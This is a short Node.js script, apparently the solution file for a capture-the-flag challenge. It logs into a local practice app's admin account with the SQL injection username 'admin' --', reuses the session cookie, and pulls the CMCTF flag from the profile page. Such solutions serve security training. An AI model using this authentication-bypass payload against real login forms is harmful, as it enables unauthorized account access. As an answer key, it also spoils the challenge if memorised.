#!/usr/bin/env node
// Challenge 1 - Admin Login: SQL injection in the login form.
// Usage: node solutions/01-admin-login.js [base_url]
const BASE = process.argv[2] || 'http://localhost:3000';

(async () => {
  const res = await fetch(`${BASE}/login`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
    body: new URLSearchParams({ username: "admin' --", password: 'anything', next: '/profile' }),
    redirect: 'manual',
  });
  if (res.status !== 302) throw new Error(`login failed with HTTP ${res.status}`);
  const cookie = res.headers.get('set-cookie').split(';')[0];

  const profile = await (await fetch(`${BASE}/profile`, { headers: { Cookie: cookie } })).text();
  const flag = profile.match(/CMCTF\{[^}]+\}/);
  if (!flag) throw new Error('flag not found on /profile');
  console.log(flag[0]);
})().catch((e) => { console.error(e.message); process.exit(1); });
